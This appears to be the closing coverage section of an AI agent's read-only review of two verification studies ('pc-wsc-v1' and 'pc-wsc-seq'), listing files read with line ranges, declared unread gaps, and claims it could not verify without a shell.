- `pc-wsc-v1/PREREG_AMENDMENT_V1_1.md` 1-63
- `pc-wsc-v1/STAGE1_REPORT.md` 1-60
- `pc-wsc-v1/ISSUE_PCWSC_V1.md` 1-49
- `pc-wsc-v1/STAGE1_VERDICT.json` — read via `read_file`; **truncated by the tool at ~2.5 KB of 18,125 B** (single line). Verdict-level claims in this report are taken from the deterministically-rendered `STAGE1_REPORT.md` (byte-parity enforced at `pcwsc_verify.py:1536-1543`) plus the visible `h1_v1_1_axis_breakdown` prefix.
- `pc-wsc-v1/prereg_amendment_v1_1.json` 1-75
- `pc-wsc-v1/prereg_pcwsc_v1.json` 1-289
- `pc-wsc-v1/pcwsc_verify.py` 1-520, 521-1040, 1041-1573 (all 1,573)
- `pc-wsc-v1/pcwsc_lab.py` 1-360, 361-720
- `pc-wsc-v1/pcwsc_compiler.py` 1-450, 451-850, 851-1224
- `pc-wsc-v1/pcwsc_real_model.py` 1-500, 501-1032
- `pc-wsc-v1/test_pcwsc.py` 1-480, 481-954
- `pc-wsc-v1/pcwsc_oracle.py` 1-300, 301-575
- `pc-wsc-v1/pcwsc_cert_emitter.py` 1-262, 263-524
- `pc-wsc-v1/c11/pcwsc_kernel.c` 1-310

Not read (declared gaps): `lean/PCWSCCompositionCert.lean` (2,700 L), `lean/VerifyAxioms.lean` (234 L), `lean/lakefile.toml`, `lean/lake-manifest.json`, `lean/lean-toolchain`, `artifacts/smollm2_360m_cert.lean`, `artifacts/smollm2_360m_manifest.json`, `artifacts/tier1_results.json`, `artifacts/tier2a_smollm2_results.json` (bulk artifacts, per instruction), `pcwsc_cli.py`, `interposition_turn0.json`.

Study 2 (`pc-wsc-seq/` + receipt):

- `PCWSC_SEQ_DEPTH_RECEIPT.md` 1-69
- `pc-wsc-seq/STAGE1_REPORT.md` 1-63
- `pc-wsc-seq/pcwsc_seq_verify.py` 1-450, 451-920, 921-1400, 1401-1900, 1901-2458 (all 2,458)
- `pc-wsc-seq/test_pcwsc_seq.py` 1-200, 201-430, 431-843 (all 843)
- `pc-wsc-seq/pcwsc_seq_oracle.py` 1-320, 321-634
- `pc-wsc-seq/pcwsc_seq_cert_emitter.py` 1-410, 411-812

Not read (declared gaps): `STAGE1_VERDICT.json` (319 L), `pcwsc_seq_lab.py` (922 L), `pcwsc_seq_real.py` (1,254 L), `lean/PCWSCSeqDepthCert.lean`, `lean/VerifyAxioms.lean`, `lean/axioms.log`, `lean/lakefile.toml`, `lean/lake-manifest.json`, `lean/lean-toolchain`, `artifacts/smollm2_seq_depth_cert.lean`, `artifacts/*.json`, `artifacts/*.axioms.log`.

Unable to verify under the read-only/no-shell constraint: SHA-256 recomputation for any of the 44 manifest entries; Lean theorem counts (233 / 42 / 237 / 29) and `leanchecker --fresh` exit codes; RSS/wall figures; 3× `-I` determinism hashes; `aletheia audit-check` output. Cross-document digest agreement (receipt ↔ report ↔ verdict) was checked textually only.

session_id: local-183e4110b98a1fd4fbf6add599fee49adf7e06bf98b46539883ae208eaee8f56
```
